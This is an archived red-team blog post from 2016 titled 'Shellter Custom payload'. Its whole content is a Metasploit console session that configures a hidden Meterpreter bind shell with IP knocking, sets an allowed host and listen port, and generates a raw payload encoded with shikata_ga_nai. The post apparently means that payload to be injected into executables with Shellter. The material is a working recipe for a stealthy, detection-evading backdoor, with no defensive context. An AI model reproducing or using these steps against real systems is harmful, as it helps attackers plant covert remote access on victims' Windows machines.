---
title: Shellter Custom payload
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Shellter_Custom_payload.html
published_at: '2016-08-05'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 12345678910111213141516msf > show payloadsmsf > use windows/meterpreter/bind_hidden_ipknock_tcpmsf payload(bind_hidden_ipknock_tcp)
  > show options Module option...
license: 版权归原作者所有
content_hash: sha256:4cab2de54f4e2254297f447ae3a48b8717d6821c7558ef0db8d8e233b1ec2ecf
---

> **原文标题**：Shellter Custom payload
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Shellter_Custom_payload.html>
> **发布日期**：2016-08-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```routeros
msf > show payloads
msf > use windows/meterpreter/bind_hidden_ipknock_tcp
msf payload(bind_hidden_ipknock_tcp) > show options

Module options (payload/windows/meterpreter/bind_hidden_ipknock_tcp):
Name      Current Setting  Required  Description
----      ---------------  --------  -----------
EXITFUNC  process          yes       Exit technique (Accepted: , , seh, thread, process, none)
KHOST                      yes       IP address allowed
LPORT     4444             yes       The listen port
RHOST                      no        The target address
msf payload(bind_hidden_ipknock_tcp) > set EXITFUNC thread
msf payload(bind_hidden_ipknock_tcp) > set KHOST 8.8.8.8
msf payload(bind_hidden_ipknock_tcp) > set LPORT 5555
msf payload(bind_hidden_ipknock_tcp) > generate -E -e x86/shikata_ga_nai -t raw -f custom_payload
[*] Writing 386 bytes to custom_payload...
```
